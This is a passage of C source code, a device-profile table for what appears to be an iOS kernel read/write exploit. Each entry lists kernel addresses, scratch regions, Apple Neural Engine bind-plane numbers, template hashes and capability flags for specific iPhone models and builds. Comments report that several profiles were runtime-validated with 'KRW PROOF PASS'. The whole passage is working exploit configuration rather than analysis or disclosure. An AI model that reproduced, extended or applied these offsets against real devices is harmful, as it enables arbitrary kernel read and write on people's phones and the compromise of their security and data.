        // Exact-build kernel __DATA,__bss ends at 0xfffffff00ad9cdb8 while
        // its writable segment ends at 0xfffffff00ada0000.  Use the final
        // page-aligned 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00ad9d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00acd00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad5d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00acd01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad5d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00acd0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad5d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A15 (iPhone14,2) on 27.0.1.  kernelcache.release.iphone14 is the
        // same 24A446 fileset image as iPhone14,3: the decoded kernel SHA-256
        // is identical (d99b7719...) and target_profile.py derives the same
        // addresses.  The ANE is AppleH11ANEInterface with HWX subtype 5;
        // its H18 carrier planes are the iPhone14,3/24A446 validated set.
        // Runtime-validated on iPhone14,2: KRW proof, Duo RemoteCall and overlay.
        .identifier = "iphone14,2-24A446",
        .machine = "iPhone14,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f40000ULL,
        .traceRingBase = 0xfffffff00af0c280ULL,
        .traceRingCounter = 0xfffffff00af24280ULL,
        .scratchBase = 0xfffffff00af21280ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1ac000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00acec0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad7a650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00acec1e0ULL,
        .bulkReadDataBase = 0xfffffff00ad7a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00acec118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad7a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 5,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // A15 (iPhone14,3) on 27.0.1.  Addresses come from the exact 24A446
        // release kernelcache.  The A15 ANE driver uses the same H18 carrier
        // geometry as iPhone19,2: x26 at planes 237/238 for reads, x24 at
        // 93/94 for UMAX, and x29 at 105/106 for the bounded zero store.  The
        // profile's ANE CPU subtype is 5; the generic H16/H18 carriers are
        // retargeted to it.  Scratch is the final 0x3000 bytes of the
        // graphics trace ring.
        .identifier = "iphone14,3-24A446",
        .machine = "iPhone14,3",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f40000ULL,
        .traceRingBase = 0xfffffff00af0c280ULL,
        .traceRingCounter = 0xfffffff00af24280ULL,
        .scratchBase = 0xfffffff00af21280ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1ac000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00acec0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad7a650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00acec1e0ULL,
        .bulkReadDataBase = 0xfffffff00ad7a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00acec118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad7a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 5,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // iPhone 13 mini (d63ap, A15).  All addresses come from the exact
        // 24B119 fileset kernelcache (target_profile.py + bulk offsets from
        // host_vm_info64).  A15 uses the same 235/236 read-sink and 91/92
        // write planes as A13/A17; hwxCPUSubtype 5 is an assumption to be
        // validated on hardware.  scratchBase follows the iPad16,1 SPTM
        // layout (trace ring + 0x15000).
        .identifier = "iphone14,4-24B119",
        .machine = "iPhone14,4",
        .build = "24B119",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f80000ULL,
        .traceRingBase = 0xfffffff00af4cdd0ULL,
        .traceRingCounter = 0xfffffff00af64dd0ULL,
        .scratchBase = 0xfffffff00af61dd0ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1ec000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ad2c0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00adba650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ad2c1e0ULL,
        .bulkReadDataBase = 0xfffffff00adba8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ad2c118ULL,
        .bulkReadAckDataBase = 0xfffffff00adba7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 5,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // A15 (iPhone14,5) on 27.2.1.  Addresses come from the exact 24B156
        // release kernelcache.  The A15 ANE driver keeps the H18 carrier
        // geometry for UMAX (x25 at 91/92) and the bounded zero store (x29 at
        // 105/106), but its enclosing frame saves the read result in x27 at
        // planes 235/236 and its program-load wrapper uses the legacy read
        // link pair at +0x2748/+0x2750.  The procedure pointer passed to
        // populateAllIOBinds lives at main-sp+0xe0, so write64_exact keeps
        // the plane 165/166 caller lane instead of H18's 163/164.  Scratch
        // is the final 0x3000 bytes of the graphics trace ring.
        .identifier = "iphone14,5-24B156",
        .machine = "iPhone14,5",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityNoTargetZero |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f80000ULL,
        .traceRingBase = 0xfffffff00af4cdd0ULL,
        .traceRingCounter = 0xfffffff00af64dd0ULL,
        .scratchBase = 0xfffffff00af61dd0ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1ec000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ad2c0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00adba650ULL,
        .hostVMInfo64Size = 0x1a0,
        // host_statistics64 flavor 3/count 4 selects slot 7. Flavor 5/count
        // 12 selects slot 2 and observes slot 7's backing-pointer field.
        .bulkReadControlBase = 0xfffffff00ad2c1e0ULL,
        .bulkReadDataBase = 0xfffffff00adba8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ad2c118ULL,
        .bulkReadAckDataBase = 0xfffffff00adba7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // The 24B156 caller reads the legacy aux/envelope pair at
        // +0x2748/+0x2750 and writes the result through saved x27 (235/236).
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 5,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
        .exactCallerProcedureLowPlane = 165,
    },
    {
        // A15 (iPhone14,7) on 27.0.1. Kernel addresses derived with
        // tools/target_profile.py from the exact iPhone14,7 24A446
        // kernelcache (sha256 c28f4fc9...0445). A15 ANE uses H11 subtype 5
        // and the H18 carrier geometry (reads 237/238, UMAX 93/94, zero
        // 105/106). Scratch is the final 0x3000 bytes of the graphics trace
        // ring (traceRingCounter - 0x3000).
        .identifier = "iphone14,7-24A446",
        .machine = "iPhone14,7",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3f20000ULL,
        .traceRingBase = 0xfffffff00aeebe00ULL,
        .traceRingCounter = 0xfffffff00af03e00ULL,
        .scratchBase = 0xfffffff00af00e00ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a190000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00accc0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad5a650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00accc1e0ULL,
        .bulkReadDataBase = 0xfffffff00ad5a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00accc118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad5a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 5,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // A16 (iPhone15,2) on 27.0.1.  Kernel addresses and H11 ANE geometry
        // derived from the exact 24A446 arm64e release kernelcache
        // (sha256 21a5fb87331651900521616a94e0222f4ff8e6ed53af6679bea3a1f440271abb)
        // with tools/offsetfinder2.  Same H11 kext geometry as the other
        // 24A446 H11 target: planes 237/238, 93/94, postLink 0x2710.
        // hwxCPUSubtype 6 (arch h15) has no native carrier; read_s6 and
        // zero_s6 are compiler-generated, write_max is a subtype-7 template
        // retargeted to 6.  Hardware admission confirmed read_s6 (10/1),
        // zero_s6 (10/1), and write_max (7/1).  Loading the expanded
        // write_exact6 graph panics H11 populateBindIO at its plane-name
        // vector bound, so compose exact writes as zero64 + write_max.  That
        // route transiently zeros the target and must keep its owner
        // quiescent between the two loads.
        .identifier = "iphone15,2-24A446",
        .machine = "iPhone15,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3e9c000ULL,
        .traceRingBase = 0xfffffff00ae66050ULL,
        .traceRingCounter = 0xfffffff00ae7e050ULL,
        .scratchBase = 0xfffffff00ad6d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a164000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00aca00f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad2d650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00aca01e0ULL,
        .bulkReadDataBase = 0xfffffff00ad2d8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00aca0118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad2d7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 6,
        .readTemplate = "read_s6_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "51f58675461f9581c129241d1a24dd031802d291e31c96b8470df7eb5407ba9a",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_s6_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "033b23a9b4f4d9cca3fd2621b0ffca87e0aa706f16e91f66a9d2d991206ff931",
        .zeroMapCount = 1,
    },
    {
        // iPhone 14 Pro (d73ap), A16, on 27.2 24B119.  Runtime-validated on
        // an iPhone15,2 on 2026-12-27 (KRW PROOF PASS total_ms=62270,
        // capabilities=0xbff, kread/kwrite/clean checks PASS, neighbors
        // preserved, restore exact); see
        // device_profiles/iphone15,2-24b119.json.  Kernel addresses come
        // from the exact 24B119 kernelcache (KernelManagement_host-514.40.8;
        // decoded fileset sha256
        // 9e9fad8e13b5a4ba4c0628372e983e372155a33f4cf7ca9ac258c459c9e3beab).
        // The A16 kernel layout and AppleH11ANEInterface code are byte
        // identical to the 24B156 build, so the values match the 24B156 row;
        // they were re-derived from the 24B119 kernelcache with
        // tools/target_profile.py and OffsetFinder2.
        .identifier = "iphone15,2-24B119",
        .machine = "iPhone15,2",
        .build = "24B119",
        // Capabilities follow the runtime-validated iPhone15,3 / 24B156
        // configuration (same templates and zeroMapCount); NoTargetZero
        // stays off.  The 24B119 device run reported capabilities=0xbff and
        // used the h12_zero_max transient-zero exact write route.
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x3ee4000ULL,
        .traceRingBase = 0xfffffff00aeaebe0ULL,
        .traceRingCounter = 0xfffffff00aec6be0ULL,
        .scratchBase = 0xfffffff00adb5000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a8000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00ace80f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad75650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00ace81e0ULL,
        .bulkReadDataBase = 0xfffffff00ad758ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ace8118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad757f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 6,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // iPhone 14 Pro (d73ap), A16, on 27.2.1 24B156.  Derived profile,
        // not yet validated on an iPhone15,2; see
        // device_profiles/iphone15,2-24b156.json.  Kernel addresses come
        // from the exact 24B156 kernelcache (sha256
        // de463e15934e22b9a5e516e2556496ff7a6f63da91120c894c8f0ec77b5f7c64).
        // iPhone15,2 and iPhone15,3 share kernelcache.release.iphone15 on
        // this build, so the values match the runtime-validated iPhone15,3
        // row, but were re-derived from the iPhone15,2 IPSW.
        .identifier = "iphone15,2-24B156",
        .machine = "iPhone15,2",
        .build = "24B156",
        // Same AppleH11ANEInterface kext and 24B156 kernel build as the
        // iPhone15,3 row; NoTargetZero stays off.
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        // __LINKINFO vmaddr 0xfffffff00aef0000 minus the kernel __TEXT
        // vmaddr 0xfffffff00700c000.
        .imageSize = 0x3ee4000ULL,
        // graphics_data_base 0xfffffff00aeaa1b8 + 0x4a28 / + 0x1ca28.
        .traceRingBase = 0xfffffff00aeaebe0ULL,
        .traceRingCounter = 0xfffffff00aec6be0ULL,
        // Kernel __DATA,__bss ends at 0xfffffff00adb4f48 while its writable
        // segment ends at 0xfffffff00adb8000.  Use the final page-aligned
        // 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00adb5000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a8000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table at 0xfffffff00ace80c8, stride 0x28.
        // Entry 1 (HOST_VM_INFO64) points at 0xfffffff00ad75650.
        .hostVMInfo64ControlBase = 0xfffffff00ace80f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad75650ULL,
        .hostVMInfo64Size = 0x1a0,
        // Read from the same table: slot 7 (0xfffffff00ace81e0, count 4)
        // holds backing pointer 0xfffffff00ad758ec; slot 2
        // (0xfffffff00ace8118, count 12) holds 0xfffffff00ad757f0.
        .bulkReadControlBase = 0xfffffff00ace81e0ULL,
        .bulkReadDataBase = 0xfffffff00ad758ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ace8118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad757f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // H11 read path: the enclosing consumer frame preserves x27 at
        // planes 235/236 and x19 at 251/252, as in the 24B156 H11 rows.
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        // AppleH11ANEInterface initializeANESoCConfig maps the DeviceTree
        // ane-type 144 to field +0x90 = 6 (arch string "h15").
        .hwxCPUSubtype = 6,
        // Subtype 6 has no native carrier: the generic subtype-7 read
        // carrier is retargeted to 6 and its layout resolves for planes
        // 235/236/251/252.
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        // Sink planes as in the 24B156 H11 rows; the subtype-7 carrier is
        // retargeted to 6.
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // iPhone 14 Pro Max (d74ap), A16, on 27.2.1 24B156.  Validated on
        // the exact build; see device_profiles/iphone15,3-24b156.json.
        // Kernel addresses come from the exact 24B156 kernelcache (sha256
        // de463e15934e22b9a5e516e2556496ff7a6f63da91120c894c8f0ec77b5f7c64);
        // the H11 evidence addresses come from its
        // com.apple.driver.AppleH11ANEInterface kext.
        .identifier = "iphone15,3-24B156",
        .machine = "iPhone15,3",
        .build = "24B156",
        // Same AppleH11ANEInterface kext and 24B156 kernel build as the
        // iPhone12,* rows; NoTargetZero stays off as in those rows.
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        // __LINKINFO vmaddr 0xfffffff00aef0000 minus the kernel __TEXT
        // vmaddr 0xfffffff00700c000.
        .imageSize = 0x3ee4000ULL,
        // graphics_data_base 0xfffffff00aeaa1b8 + 0x4a28 / + 0x1ca28.
        .traceRingBase = 0xfffffff00aeaebe0ULL,
        .traceRingCounter = 0xfffffff00aec6be0ULL,
        // Kernel __DATA,__bss ends at 0xfffffff00adb4f48 while its writable
        // segment ends at 0xfffffff00adb8000.  Use the final page-aligned
        // 0x3000 bytes of that linker padding.
        .scratchBase = 0xfffffff00adb5000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a1a8000ULL,
        .textExecProbeSize = 0x100000ULL,
        // host_statistics64 cache table at 0xfffffff00ace80c8, stride 0x28.
        // Entry 1 (HOST_VM_INFO64) points at 0xfffffff00ad75650.
        .hostVMInfo64ControlBase = 0xfffffff00ace80f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00ad75650ULL,
        .hostVMInfo64Size = 0x1a0,
